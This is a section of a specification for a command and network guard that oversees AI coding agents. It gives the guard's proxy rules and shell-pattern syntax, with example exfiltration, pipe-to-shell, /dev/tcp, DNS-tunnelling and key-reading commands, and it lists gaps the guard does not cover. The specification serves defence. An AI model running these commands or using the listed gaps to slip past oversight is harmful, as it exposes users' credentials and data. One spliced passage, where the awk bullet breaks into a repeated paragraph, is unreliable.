  TLS to its host as for a `tls: terminate` secret (§2.1) and checks each request before
  anything goes upstream; a refusal is a `request-rule` row naming the method and the
  rule, never the path. `openmoat run`'s proxy terminates for its session. The standalone
  `openmoat proxy` terminates only for a session that received the proxy CA's trust files:
  Claude Code's `SessionStart` hook writes the CA's certificate and a bundle to
  `$TMPDIR/moat-session-<id>-ca/` and exports `NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE`,
  `REQUESTS_CA_BUNDLE`, `PIP_CERT`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO` and
  `CARGO_HTTP_CAINFO` in the session's environment file, beside its credential, which
  then carries the trust mark (§9). A connection it cannot terminate (another agent's,
  one without a credential, or no CA that covers the host) is refused with
  `request-rule` under `requests_untrusted: refuse`, the default, or relayed unread with
  a note under `relay`.
- **A proxy CA** (`openmoat proxy ca init`) covers the hosts of those entries as well as
  the `tls: terminate` secrets'. Without one, or with one made before a host was added,
  `openmoat run` stops before the agent starts, and `openmoat proxy` says so at start-up
  and refuses (or relays) the host's connections; a host a repository's entry adds that
  the CA does not cover is refused (or relayed) the same way, never terminated.
  `openmoat doctor` and `openmoat status` name such a host, and say when a CA exists
  without the `exfil-endpoints` pack. `hook_only` entries need none.
- **Session taint.** After a secret read, a terminated tunnel to a `requests:` host stays
  open for reads: `GET`, `HEAD` and `OPTIONS` without a body pass, anything else is
  refused with `session-taint` (§4.1). Every other host keeps the whole-host refusal
  (§5.2).
- **Repository policies and packs** may add entries with `deny` lists only, trusted or
  not (§10, §11); an `allow` list there is a parse error, and `requests_untrusted` is your
  own policy's alone. Their entries are held by the hook alone (`hook_only`) unless your
  own policy has the proxy hold the same host, so a repository cannot make the proxy
  terminate, and without a CA refuse, a host your git and package managers use.
- **The default policy** ships one hook-only entry, `exfil-gists`, for GitHub's gist
  endpoints, and a commented recipe for one the proxy holds. The signed-pack source
  `crates/openmoat-core/policies/packs/exfil-endpoints.yaml` lists the same denies
  (§11), held by the proxy only where your own policy has it hold api.github.com.
- **After a secret read**, a tainted session's reads through a terminated tunnel are
  also limited to a target of at most 2048 bytes, so a long query cannot carry it.
- `openmoat policy lint` warns about an entry no `net` or `fetch` allow rule reaches, and
  says what the proxy needs for an entry without `hook_only`.
- **What they do not do**: read bodies (an allowed write endpoint, such as an issue
  comment, can still carry data), tell a GraphQL query from a mutation (`POST /graphql` is
  one path), or read HTTP/2, which terminated tunnels refuse (THREAT_MODEL T12).

## 3. Pattern syntax

### 3.1 Shell patterns
Tokenised with the same lexer as commands, so `a|b` and `a | b` are equal.

- Each token is a glob matched against exactly one argument: `git push --force*` matches `git push --force-with-lease`.
- git's global options are the one normalisation: `git -C dir push --force`, `git -c k=v reset --hard` and `git --git-dir=x push …` are matched as `git push --force`, `git reset --hard` and `git push …`, and `-C`/`--git-dir`/`--work-tree` values are `fs.read`s. A `-c`/`--config-env` key outside a short inert list (`user.name`, `user.email`, `commit.gpgsign=false`, `init.defaultBranch`, `advice.*`, `color.*`, `column.*`, `i18n.*`, `log.*`, `core.autocrlf`, `core.safecrlf`, `core.quotepath`, `core.abbrev`, `pull.rebase`, `pull.ff`, `push.default`, `push.autoSetupRemote`, `fetch.prune`, `rebase.autostash`, `rebase.autosquash`, `merge.conflictstyle`, `diff.renames`, `status.short`, `gc.auto`; `shell/git.rs`), `--exec-path=` or an unknown global option can make git run a program (`core.fsmonitor`, `core.hooksPath`, `alias.*`, `credential.helper`, `include.path`, …), and `--git-dir` names the directory git takes its config and hooks from (one planted in the project with ordinary writes), so the command is also checked as written, which no `git <subcommand>` allow matches. The environment cannot do the same: setting any `GIT_*` variable (`GIT_DIR`, `GIT_CONFIG_COUNT`/`GIT_CONFIG_KEY_<n>`/`GIT_CONFIG_VALUE_<n>`, `GIT_CONFIG_PARAMETERS`) is denied by `env-poison`.
- Tokens are compared as written; flags are not normalised. `rm -rf ~` does not match `rm -fr ~` or `rm -r -f ~`; list every spelling you mean, or guard the path instead: an `fs.write` rule sees every spelling of it (the default `destructive` rule denies `fs.write` of `~` and `/`).
- A bare `*` matches **any number** of arguments, including none: `sudo *` matches `sudo`, `curl * | sh` matches `curl -fsSL https://x | sh -s`. It stays inside one pipeline: it crosses `|` but never a list separator (`;`, `&&`, `||`, `&`), so `git push * -f*` reads the options of that `git push` and not the `--format=` of a `git for-each-ref` later on the line, while `git status && git push -f` is still matched by its own `git push -f` command. A token that is itself `;` or `&&` matches that separator.
- A pattern is a **prefix**: `git status` also matches `git status --short`.
- A leading `!` makes the pattern an exclusion within its list, as for globs (§3.2): `shell: ["find *", "!find * -exec*"]` allows `find . -name x` but not `find . -exec rm {} \;` (ADR-012).
- A trailing bare `$` ends the match: the command must have no further arguments. `env $` matches `env` alone, not `env FOO=1 git status`; `export -p $` matches `export -p` but not `export -p FOO`. A `$` anywhere else is an ordinary token, and a pattern that is only `$` is rejected by the linter (ADR-010).
- Pipelines and lists are matched per command **and** as whole suffixes, so `base64 -d | sh` is caught in `echo … | base64 -d | sh`. `|&` (pipe stdout and stderr) is a `|`.
- A decoder stage that feeds an interpreter reading stdin, anywhere later in the same pipe chain, is also reported as the canonical pipeline `<decoder> -d | <interpreter>` (`base64 -D x | tr a b | bash -s` → `base64 -d | bash`), so one rule `* -d | bash` covers every decoder spelling. An interpreter given a script file or inline code (`bash build.sh`, `sh -c …`) is not reading its program from stdin and does not produce it. More generally, every stage that runs its stdin as its program is also reported after each run of the stages before it in the same pipe chain, with its own options dropped: `curl URL | tee x | sh -s -- --yes` is also `curl URL | tee x | sh` and `tee x | sh`. A rule anchored on the consumer (`curl * | sh $`, the default `pipe-to-shell`) therefore matches it whatever its options, and not a consumer whose program is on the command line (`curl URL | python3 -I -c CODE`, `| node -e CODE`, `| perl -ne CODE`), which reads the stream as data, like `| jq .` or `| grep -o …`. The consumers that count: a shell without `-c` or a script (`sh`, `bash -s --`), an interpreter without inline code or a script (`python3`, `python3 -`, `python3 -I`, any versioned `python…` such as `python2.7`, `node -`, `perl`, `ruby`, `php`, `deno`, `bun`, `pwsh`), `source` or `.` of `/dev/stdin`, and `xargs` starting any of them (`xargs sh` runs the files the stream names, `xargs -I {} sh -c '{}'` the stream itself), reported as the program xargs starts. A command substitution in the text a shell runs as its program is reported the same way, since the shell runs what the inner command prints: `sh -c "$(curl URL)"` and `bash -c "$(wget -qO- URL)"` are also `curl URL | sh` and `wget -qO- URL | bash`, `eval "$(curl URL)"` is also `curl URL | sh`, each command of the substitution counts as a producer (`$(cd d; curl URL)`), a decoder in it gives `<decoder> -d | sh`, and the shell may sit behind a wrapper (`env timeout 60 bash -c "$(curl URL)"`). Single quotes keep the substitution for the inner shell (`sh -c '$(curl URL)'`, which runs the download's first word as a command), and a substitution elsewhere (`echo "$(date)"`, a script's arguments) is not program text.
- A copy or move (`cp`, `mv`, `ln`, `rsync`, `scp`) into a directory writes the entry named after each source, not the directory (`shell/copy.rs`): `cp f ~/` and `cp -t ~ f` write `~/f`, `rsync -a dist ~/` writes `~/dist`. A destination is a directory when it ends with `/`, is `~`, `.`, `..` or `$HOME`, or is given with `-t DIR`/`--target-directory` (`cp`, `mv`, `ln`). Any other destination (`mv dir newname`, or anything under `-T`) may be replaced itself, so it stays the write; `mv` also writes each source, so `mv ~ /tmp/` is still a write of `~`. When the names copied in are not on the command line (a source ending with `/`, whose contents `rsync` copies; `~`, `.` or `..` as the source; a word the shell expands such as `*` or `$X`; or a remote source such as `host:f`) the directory itself stays the write, since any entry in it may be replaced. A remote `scp`/`rsync` destination (`host:/tmp/`, `rsync://host/m`) is on another machine and is not a local write. macOS `ditto SRC DST` and `pax -rw SRC DIR` are copies too: `ditto` also writes `DST` itself (a source directory's contents merge into it), and `pax` writes `DIR` and each source's path below it as given (`pax -rw .claude/x ~/w/` writes `~/w/.claude/x`); `cpio` writes every operand (`cpio -p DIR` copies into `DIR`). The GNU tools Homebrew installs with a `g` in front (`gcp`, `gmv`, `gln`, `grm`, `gtouch`, …) are read as `cp`, `mv`, `ln`, `rm`, `touch`, and `busybox` and `toybox` run their applet like a wrapper (`busybox cp a b` is `cp a b`).
- An extraction writes into the folder it is given (`shell/extract.rs`): `tar`, `gtar` and `bsdtar` in extract mode (`-x`, an `x` in an option cluster or in the bundled first word such as `xzf`, `--extract` or a prefix of it, `--get`) write each `-C DIR`, `-CDIR`, `--directory DIR`/`--directory=DIR` (or a prefix of it, bsdtar's `--cd`), a relative one taken inside the one before it, and without one the working directory; `unzip` writes `-d DIR` (also `-dDIR` and a cluster ending in `d`), and without one the working directory unless `-l`, `-t`, `-v`, `-p`, `-c`, `-z` or `-Z` lists, tests or prints instead. The names inside the archive are not on the command line, so the folder is the `fs.write`: `tar xf e.tar -C ~/.claude` and `unzip e.zip -d ~/.moat` are denied by `kernel-self`, `tar xf e.tar -C /p/.git` needs review (`git-internals`), `tar xf e.tar -C ~` (and `tar xf e.tar` run in `~`) is denied by `destructive`, and an extraction into a folder that holds a path a deny rule writes needs review (`protected-contents`, §3.2). `ditto -x SRC DST` is a copy and writes `DST`. The archive and a `-C` folder are still reads.
- `git restore PATH` and `git checkout [<tree-ish>] [--] <pathspec>…` rewrite each path in the working tree from the index or a commit, so each is an `fs.write` (`shell/git.rs`): every word after `--`; without `--`, every operand after the first, and a first one that can only be a path (no ref name starts with `.`, `/` or `~` or holds `*`, `?` or `[`, so `git checkout .claude/hooks/x.sh` is a write and `git checkout main` is not); `--pathspec-from-file` writes the working directory. So `git checkout main -- .github/workflows/ci.yml` needs review (`runs-later`) and `git checkout -- ~/.claude/settings.json` is denied (`kernel-self`), as `git restore` of them is; inside the project the writes are allowed by `project-fs`, so `git checkout -- src/main.rs` keeps its verdict.
- A hard link is a write of the file it links to as well (`ln`, `link`, `cp -l`/`--link`, `rsync --link-dest`). `ln` options are read as `ln` reads them: `-S`/`--suffix` and `-t`/`--target-directory` take the next word as their value, so `ln -S -s a b` and `ln -t -s a` make hard links; and since BSD `ln` (and GNU's under `POSIXLY_CORRECT`) stops reading options at the first operand, only an `-s` before it makes the link symbolic (`ln a b -s` is a hard link). An unknown or ambiguous long option (`--s`) is read as a hard link.
- Commands inside `sh -c "…"`, `eval`, `$( … )`, backticks, subshells and wrappers (`sudo`, `env`, `xargs`, `timeout`, `nohup`, …) are classified as their own commands. So are the commands of launchers that change something about the process they start or start it elsewhere: `flock` (also its `-c`/`--command` string), `taskset`, `chrt`, `numactl`, `unshare`, `nsenter`, `prlimit`, `setpriv`, `chpst`, `cgexec`, `firejail`, `sandbox-exec`, `arch`, `strace`, `ltrace`, `valgrind`, `catchsegv`, `gdb --args`, `faketime`, `torsocks`, `proxychains`, `systemd-run`, `systemd-inhibit`, `daemonize`, `start-stop-daemon` (`--exec`/`--startas` with the words after `--`) and `launchctl submit` (the command after `--`, and the program `-p` names). Since an option these tables do not know could take the command as its value, every later word of a launcher that starts a shell or `openmoat`/`moat` is also classified as the start of a command. The job `at` and `batch` read from stdin (a here-string, a here-document, `echo … |`) is classified as a command line, and `-f FILE` is a read of `FILE`. A `)` with no matching `(`, or a `(` never closed, makes the command `unparseable`.
- A redirection to the data sink or to the command's own output is not a file write: `2>/dev/null`, `>/dev/null 2>&1`, `&>/dev/null`, `>/dev/stdout`, `2>/dev/stderr`, `>/dev/fd/1` and `>/dev/fd/2` add no `fs.write`, and `</dev/null`, `</dev/stdin` and `</dev/fd/0` add no `fs.read` (`shell/tables.rs`). The target is compared after the usual path resolution, so `2>/dev/../dev/null` is the sink too, while a glob (`>/dev/nul?`) is not. Every other device is a path like any other: `>/dev/tty`, `>/dev/fd/3`, `>/dev/stdin` and `>/dev/disk0` are writes, and `/dev/null` as a command operand (`cp x /dev/null`) is still checked as one. The rest of the command is classified as before, so `cat ~/.ssh/id_rsa 2>/dev/null` is still denied.
- A redirection to or from `/dev/tcp/HOST/PORT` or `/dev/udp/HOST/PORT`, in any form (`>`, `>>`, `<`, `<>`, `>&`, with or without a descriptor number, as in `exec 3<>/dev/tcp/HOST/PORT`), is a connection bash opens to `HOST`, so it is also a `net` action for `HOST`, judged like `curl` to it: an unlisted host is denied by `default.net`, `169.254.169.254` by `cloud-metadata`, and `127.0.0.1` defers (`local-net`). The path stays an `fs.read`/`fs.write` as well. Only that exact spelling in a redirection counts, as in bash: `/dev/../dev/tcp/…` and a program operand (`cat /dev/tcp/x/1`, a real path on Linux) are paths like any other. A host the line does not show (`/dev/tcp/$H/443`) is a `net` action for the text as written, which no allow rule names.
- A `<<<` here-string is the command's stdin, not a file: `cat <<< ~/.ssh/id_rsa` prints text and reads nothing. `$( … )` and `$VAR` inside it are evaluated like anywhere else (`cat <<< "$(curl …)"`, `curl -d @- … <<< "$GITHUB_TOKEN"`), and a shell or interpreter that reads its program from stdin runs it (`bash <<< 'cat ~/.ssh/id_rsa'` is classified as `cat ~/.ssh/id_rsa`).
- A here-document body is stdin data too. With an unquoted delimiter the shell expands `$( … )`, backticks and `$VAR` in it, so they are evaluated (`cat <<EOF` with a `$(curl …)` line is a network action); a quoted delimiter (`<<'EOF'`, `<<"EOF"`, `<<\EOF`) keeps the body literal. `<<-` strips leading tabs from every body line, as the shell does, before the body is classified. Either way a shell or interpreter reading its program from stdin runs the body (`bash <<'EOF'` is classified as the commands in it). The same holds one pipe later when the line shows the data: a bare `cat` passes on its here-document or here-string, and `echo`/`printf` their arguments, so `cat <<'EOF' | sh` and `echo 'cmd' | sh` are classified like `sh <<'EOF'`. Only `\n` is read in that text: any other escape, or a `printf` `%` format, means the line does not show what is printed (`printf '\x63at .env' | sh`), and the shell then needs review. The output of any other program (`rev`, `tr`, `cat FILE`, `… | tee log | sh`) and of a `( … )` group is not followed either: the shell reading it is the atom `<shell> @stdin`, which `opaque-code` holds for review.
- A shell's options are read the way the shell reads them, for `sh`, `bash`, `zsh`, `dash`, `ksh` and `fish`: `c` anywhere in a cluster (`bash -lc`, `sh -ec`, `zsh -ic`), long options (`--login`, `--norc`, `--rcfile FILE`; `sh` takes bash's, since it is bash on macOS and dash, which rejects them all, then runs nothing), options that take a value (`-o pipefail`, `+O extglob`) and `--` all lead to the same command string, which is classified on its own. `bash -o pipefail` reads its program from stdin; `pipefail` is not a script. An option the classifier does not know for that shell (`bash --frobnicate -c …`) makes the command `unparseable`, because it could consume the command string.
- The pattern of `grep`, `egrep` and `fgrep`, their first operand, is text grep never opens (`grep -n '\.env' notes.md` reads only `notes.md`), when only flags without a value (or `--name=value` options) come before it. With `-e`, `-f`, `--regexp` or `--file` anywhere on the line every operand is a file, since GNU grep finds options after operands too (`grep ~/.ssh/id_rsa -e x` reads the key); after any other option the word is checked as a path. `tr` takes character sets, never files; a word that is a path on its own (`/`, `/etc`) is still read. `df` names the file system holding each path and opens nothing under it (`shell/tables.rs`), so `df -h ~` is no read of the home folder, while `du -sh ~` walks it and is.
- `fd`'s first operand is a regular expression, not a path, when only flags without a value come before it (`fd '\.rs$'`, `fd -H x`); after any other option it is checked as a path too. `gofmt -w` rewrites its operands, which become `fs.write`s, as does the `-cpuprofile` file. `command -v name` and `command -V name` only print how `name` resolves, so `name` is not classified as a command; plain `command name` runs it and is.
- `make` (and `gmake`) arguments that run code of the caller's choosing become their own `make <argument>` shell action, so a `make test*` allow does not cover them: `--eval`/`-E` text, `-e`/`--environment-overrides`, and the variables `SHELL`, `.SHELLFLAGS`, `MAKESHELL`, `MAKEFLAGS`, `MFLAGS`, plus any `NAME!=command`. The `--eval` text, `!=` commands, `$(shell …)` calls in variable values and the `SHELL=` program are classified as commands; `--file=`, `--makefile=`, `--directory=` and `--include-dir=` values are file reads. `make build -j4 CC=clang` is unaffected.
- Text tools (`sort`, `uniq`, `cut`; `shell/text.rs`) have their options read the way getopt reads them, GNU order included (options after operands). An option value is data, not a file: `cut -d '/' -f 2 x` reads only `x`. A value that follows an operand is also a file, since BSD getopt stops at the first operand. Files they write are `fs.write`s: `sort -o FILE`/`--output`/`-T DIR` and `uniq`'s second operand (`uniq in out`). An option the classifier does not know, including GNU abbreviations of long options, becomes its own `<program> @<option>` shell action (`sort @--compress-program=gzip`), which `text-tools` excludes, so the command needs review.
- Option values that name files (`shell/path_options.rs`) are read in every spelling the tool takes: the next word (`cmake -B dir`), after `=` (`--target-dir=dir`) and, for a single-letter option, attached (`cmake -Bdir`). For `cmake`, `ctest`, `go`, `dotnet`, `mvn`, `gradle`, `cargo`, `make`, `npm`, `pnpm`, `yarn`, `tsc`, `pytest` (also `python -m pytest`), `uv`, `rake`, `rspec` (also `bundle exec rspec`), `phpunit`, `docker` and `swift`, an output or build directory is an `fs.write` (`cmake -B`/`--build`, `go build -o`, `dotnet -o`, `cargo --target-dir`, `pytest --basetemp`, `mvn -Dmaven.repo.local=`, …) and an input an `fs.read` (`cmake -S`, `go -C`/`-modfile`, `mvn -f`/`-s`, `gradle -p`, `make -C`/`-f`/`-I`, `uv run --directory`, …), so outside the project the default policy defers them. An option that loads code from a file or module (`cmake -C`/`-P`/`--toolchain`, `ctest -S`, `gradle -I`/`--init-script`, `cargo --config`, `pytest -p` other than `-p no:<name>`, `rake`/`rspec -r`/`--require`, `phpunit --bootstrap`, `dotnet test --test-adapter-path`) leaves the command `unparseable`, so no allow rule covers it (§4 step 5: the default policy defers it). For every program, a short option with a path attached (`-X/…`, `-X~/…`, `-X./…`, `-X../…`, `-X=/…`) is an `fs.read` and an `fs.write` of that path (`git diff -O/tmp/order`, `ssh -i~/.ssh/id_rsa`); `-j4`, `-O2`, `-DNAME=1`, a bare `/` (`tr -d/`), the backup suffix of `sed -i~` and patterns attached to `grep -e`, `rg -e`/`-g`, `ag -G` or a `tr` option are not paths, while `grep -f/x` reads `/x`.
- Database shells (`sqlite3`, `sqlite`, `duckdb`; `shell/database.rs`) open their database file read-write and create it when missing, so the database operand is an `fs.write`, a plain name included (`sqlite3 audit.db 'delete …'` after `cd ~/.moat` meets `kernel-self`). Their SQL and dot-commands open more files (`attach '…'`, `.open`, `.output`, `.backup`, `vacuum into '…'`), so every word that looks like a path in an SQL argument, a `-cmd`/`-c`/`-s` value or stdin the line shows is an `fs.write` too; a `file:` URI is its file. Only `-readonly` turns these into `fs.read`s. `-init FILE` is a read, and `:memory:` is no file. No default rule allows these tools (`.shell` runs programs), so they are never `allow` (the default policy defers them).
- A `sed` script is data too (`shell/sed/`): its words are not files (`sed -n '/^fn/,/^}/p' f` reads only `f`). The script is read with the commands and addresses GNU and BSD sed share (`p`, `d`, `s///`, `y`, `a`/`i`/`c`, `b`/`t`/`:`, `q`, `l`, `=`, `n`, `N`, `g`, `h`, `x`, `{}`, …). `r FILE`/`R FILE` are `fs.read`s and `w FILE`/`W FILE`/the `s///w FILE` flag `fs.write`s of `FILE` taken literally (sed does not expand `~`). A script that runs a command (`e`, the `s///e` flag), uses any other command, or cannot be read completely becomes a `sed @<script>` shell action, as does a script the shell expands a variable or a command substitution into whose value the line does not show (`read n; sed -n "${n}p" f`, where `n` may be `1e id`; `"$n"` reads as the address `$` and the command `n`), and so do `-f FILE` (whose `FILE` is also an `fs.read`) and unknown options. `-i`/`--in-place` makes every file operand an `fs.write`, and its backup too (`-i.bak` writes `f.bak`; a suffix with `/` or `*`, which GNU sed reads as another directory, is reported). A bare `-i` is read both ways: GNU sed takes no suffix, BSD sed takes the next word. `-i ''` is the BSD empty suffix (the next operand is checked as a script and as a file), `-i -e …` gives BSD the suffix `-e`, and any other word after a bare `-i` (`sed -i 's/a/b/' f g`, a script to GNU and a suffix to BSD) is reported, except as the last two words with no script before them: in `sed -i 's/a/b/' f` BSD sed takes `f` as its script, has no file left to edit and stops before reading input, so when `f` holds no `w` (the only command that acts while the script is compiled) the command is GNU's reading alone and writes `f`.
- An `awk` program is data as well (`shell/awk.rs`); its words are not files (`awk '/error/ {print}' log` reads only `log`). awk stops reading options at the program, so only `-F` and `-v` before it are options, and every later word is a file or an assignment. A program containing `system`, `getline`, `ENVIRON`, `ARGV`, `close(`, `fflush(` or `@` (gawk's `@include`, `@load`, indirect calls), a `|` that is not part of `||` (a pipe), or a `>` after its first `print` (output redirection), becomes an `awk @<program>` shell action, as do a program the shell expands a variable or a command substitution into (`awk "$prog"`), `-f FILE` and any other option. The words are looked for in the raw text, strings and regexes included, so quoting cannot hide them, and a string that happens to contain one needs review. `|` and `>` are looked for outside string and regex literals, where awk reads them as a pipe or a redirection; inside one they are alternation or text, so `/a|b/ {print}`, `/- Only a `$` the shell expands is an `env.read`: an unquoted or double-quoted `$NAME`/`${NAME}` (`"$AWS_SECRET_ACCESS_KEY"` is a read), one in an unquoted here-document body, or one in a `<<<` word outside single quotes. The lexer records which part of each word came from single quotes, so `$p` in `sed -n '$p'` and `$NF` in `awk '{print $NF}'` read nothing, and in `'$p'"$TOKEN"` only `TOKEN` is read. Code handed to another shell is classified again as that shell sees it: `sh -c 'echo $SECRET'` and `eval 'echo $SECRET'` read `SECRET`. `$'…'` (ANSI-C quoting) is decoded the way bash decodes it (`\x2f` and `\057` are `/`, `\'` a quote), so `cat $'\x2f'Users/me/.ssh/id_rsa` is a read of that key and `$'moat'` is `moat`; a `$` in the decoded text is still scanned as if unquoted. `$"…"` (locale quoting) is read as `"…"`. A quoted here-document delimiter (`<<'EOF'`) keeps the body literal. `$1`-style field references are not variables and stay allowed. A test of whether a variable is set shows nothing of its value and is no `env.read`: `[ -n "$X" ]`, `[ -z "$X" ]`, `test -n "$X"` and `[[ -n $X ]]` when the single `$X`/`${X}` is the operand of `-n`/`-z` (`[ "$X" = y ]`, `[ -n "${X:0:4}" ]` and `[ -n "$X$Y" ]` are reads), and the expansions `${#X}` (its length), `${X:+word}` and `${X+word}` (the word, or nothing; a `$` inside the word is its own reference, so `${X:+$X}` reads `X`). Where GNU and BSD sed would split a script differently (a delimiter inside a bracket expression, text after a label), or take a different word for the script (BSD stops at the first operand, so in `sed p -e x f` it runs `p` and reads `-e` and `x`), every reading is checked and the word stays a file too.
- A `perl -i` with `-p` or `-n` whose one `-e` program is only `s` substitutions (`perl -pi -e 's/a/b/g' f`, `-0pi`, `-pi.bak`, `-i -pe`, `-ni`, `-0777 -pi`; any delimiter or bracket pair, `s|a|b|; s/c/d/`) rewrites the files it names and opens nothing else (`shell/in_place.rs`): each file, and its backup, is an `fs.write`, the program is data, and the shell action is the canonical `perl @substitute <program>`, which `text-tools` allows, so the path rules decide (`src/lib.rs` allows, `~/.zshrc` is `shell-rc`, a hook under `.git` is `git-internals`). The `e` flag (which runs the replacement as code), a `$` that is not a capture (`$1`, `${1}`, `$&`) or an anchor, an `@` or a backtick (interpolation such as `@{[ system("id") ]}` runs code), `(?{ … })` in the pattern, anything beside the substitutions (`use …`, `system`, `open`), a `-M` module, a second `-e`, a program file, a program the shell expands a variable into, or no `-i` (`perl -pe 's/a/b/'` prints, so it writes nothing) is not recognised, and the command is decided as any other inline program (§3.1 below).
- Only a `$` the shell expands is an `env.read`: an unquoted or double-quoted `$NAME`/`${NAME}` (`"$AWS_SECRET_ACCESS_KEY"` is a read), one in an unquoted here-document body, or one in a `<<<` word outside single quotes. The lexer records which part of each word came from single quotes, so `$p` in `sed -n '$p'` and `$NF` in `awk '{print $NF}'` read nothing, and in `'$p'"$TOKEN"` only `TOKEN` is read. Code handed to another shell is classified again as that shell sees it: `sh -c 'echo $SECRET'` and `eval 'echo $SECRET'` read `SECRET`. `$'…'` (ANSI-C quoting) is decoded the way bash decodes it (`\x2f` and `\057` are `/`, `\'` a quote), so `cat $'\x2f'Users/me/.ssh/id_rsa` is a read of that key and `$'moat'` is `moat`; a `$` in the decoded text is still scanned as if unquoted. `$"…"` (locale quoting) is read as `"…"`. A quoted here-document delimiter (`<<'EOF'`) keeps the body literal. `$1`-style field references are not variables and stay allowed. Where GNU and BSD sed would split a script differently (a delimiter inside a bracket expression, text after a label), or take a different word for the script (BSD stops at the first operand, so in `sed p -e x f` it runs `p` and reads `-e` and `x`), every reading is checked and the word stays a file too.
- A package install is read for the names it fetches from a registry (`shell/installs.rs`, ADR-030): `npm install|i|add`, `pnpm add`, `yarn add`, `yarn global add`, `bun add` (npm); `pip install` (`pip3`, `pip3.12`, `python -m pip`), `uv pip install`, `uv add`, `uv tool install`, `poetry add`, `pipx install` (PyPI); `cargo add` and `cargo install` (crates.io); `gem install` (RubyGems); `go get` and `go install` (Go modules). Versions, extras, markers and options are taken off each name (`requests==2.32`, `uvicorn[standard]`, `@types/node@20`, `serde@1`, `cobra@v1.8.0`). Paths, URLs, archives, git sources (`--git`, `--path`, `github:user/repo`) and requirement files name no registry package, and an install from the lockfile (`npm install`, `pip install -r requirements.txt`) names none. An install gives no atom of its own unless a name is a near miss, so it is decided by its command as before (a rule names a package through the command: `deny: shell: ["npm install event-stream"]`). A name that is not on the bundled list of popular names for its registry but is one edit away from a listed name of five characters or more (a letter added, dropped, changed or two swapped), differs from it only in `-`, `_` and `.` or in doubled letters, or adds or drops a squatter's prefix or suffix (`node-`, `-js`, `.js`, `python-`, `py`, `-py`, `rust-`, `-rs`, `ruby-`, …) gives the atom `@package-near-miss <ecosystem> <name> <popular name>`, with the ecosystem `npm`, `pypi`, `crates`, `rubygems` or `go`, which `package-near-miss` holds for review (§6). Names are compared as each registry compares them: PyPI ignores case and treats `-`, `_` and `.` alike, crates.io ignores case and `-`/`_`, and a Go module's `/v2` suffix does not count.
- A command that fetches a package and runs it at once (`shell/installs/runs.rs`, ADR-102) names the package it fetches: the value of `-p`/`--package` (`npx`, `bunx`, `pnpx`, `npm exec`, `npm x`, `pnpm dlx`, `yarn dlx`, `bun x`), `--from` (`uvx`, `uv tool run`, which also fetch each `--with`) or `--spec` (`pipx run`), otherwise the first word after the options. A near miss gives `@package-near-miss` as an install does; any other name on neither the popular list nor the tool list (`data/top-packages/<ecosystem>-tools.txt`: `create-next-app`, `drizzle-kit`, `pyright`, …) gives `@package-run-unknown <ecosystem> <name>`, which `package-run-unknown` holds for review (§6); a listed name gives no atom. An npm runner's first word with no version and no package option (`npx tsc`) may be a program the project installed: the atom ends in `or-local-program`, and `openmoat guard` drops it when `node_modules/.bin/<word>` exists in the working directory or a parent up to the project root. It also drops the atom when the nearest `package.json` (`dependencies`, `devDependencies`, `optionalDependencies`), `pyproject.toml` or `uv.lock` declares the word as a package; a program is never matched through the package that provides it, and a near miss keeps its own review. `--no`, `--no-install` and `--offline` fetch nothing, so they name none; `pnpm exec`, `yarn exec` and `uv run` run what is already installed and are not read.
- A name a program that names hosts gets, built at run time (`dig $(whoami).evil.com`, `nslookup ${X}.evil.com`, `host -t txt $C.evil.com`), names the fixed domain after its last expansion: the lookup goes to that domain's name server and carries what the name was built from (DNS exfiltration). It is a `net` atom when the built part is a command's output (`$(…)`, backticks), or a variable for a program that is not an HTTP client; a plain variable in an HTTP client's URL (`curl https://$BUCKET.s3.amazonaws.com/x`) adds nothing, so the request defers as the URL written out does. `drill`, `kdig`, `delv`, `getent` and `resolvectl` name hosts as `dig` does.
- A command substitution in the program's place (`$(curl URL)`, also inside a shell's single-quoted string, which that shell expands), in an interpreter's inline code (`python3 -c "$(curl URL)"`), or in the command `find -exec` or `xargs` runs is the substituted command piped into the program that runs it, so `curl URL | sh`'s rule decides it (`pipe-to-shell`).

### 3.2 Path, host and name globs
- `*` matches within one path segment; `**` matches across segments: `~/.ssh/**`, `**/.env.*`.
- Hosts are matched lowercase without userinfo, port, trailing dot or IPv6 brackets (`http://u@[::1]:8080/` is `::1`). A word with a scheme is always a URL, so `http://localhost`, `http://intranet` and numeric forms such as `http://2130706433/` are network actions; a word without a scheme counts only as a dotted name under a known top-level domain or an IPv4 address.
- `~` and `${project}` are expanded in patterns before matching; `${project}` is the git root above the call's working directory (or the directory itself when there is no repository). When the project root or the home directory is reached through a symlink (macOS `/tmp` → `/private/tmp`, `~/code` → `/Volumes/dev/code`, a Windows 8.3 short name), each pattern naming it is expanded for both spellings, exclusions included: `${project}/**` matches `/tmp/x/a` and `/private/tmp/x/a`, and `!${project}/.git/**` excludes both. When `MOAT_HOME`, `CLAUDE_CONFIG_DIR`, `CODEX_HOME` or `CURSOR_CONFIG_DIR` moves `~/.moat`, `~/.claude`, `~/.codex` or `~/.cursor`, a pattern naming that directory or a path below it also matches the same path under the moved one (as written and with its symlinks resolved): with `CLAUDE_CONFIG_DIR=/srv/claude`, `~/.claude/settings.json` also matches `/srv/claude/settings.json`. The CLI reads the variables and the directories `openmoat init` recorded (`~/.moat/hosts.json`), and both are covered when they differ; the hook, `openmoat policy check`, `openmoat run` and the Standard-tier settings all see the moved directories. `$HOME` and `${HOME}` are expanded in the *action's* path (so `cat $HOME/.ssh/id_rsa` is seen as `~/.ssh/id_rsa`) but not in patterns: write `~` in rules.
- A leading `~name` in an action's path is a home directory, as the shell expands it: `~me/x` is `~/x` when `me` is the last component of your home directory. Any **other** `~<otheruser>` cannot be placed from the pure core: homes do not always sit next to each other (root's `/root` on Linux, homes under `/srv`, networked homes, Windows service accounts), so a guessed `/<parent-of-home>/<name>` could judge one path while the OS reads another. `~<otheruser>` is therefore unresolvable: a command naming it gets rule `unparseable` (§4 step 5), as `~-` already does, and `openmoat guard` never claims a cross-user path is allowed from a layout guess (#400). `~+` is the working directory. `~-` (the shell's previous directory) cannot be known, so a command naming it gets rule `unparseable`.
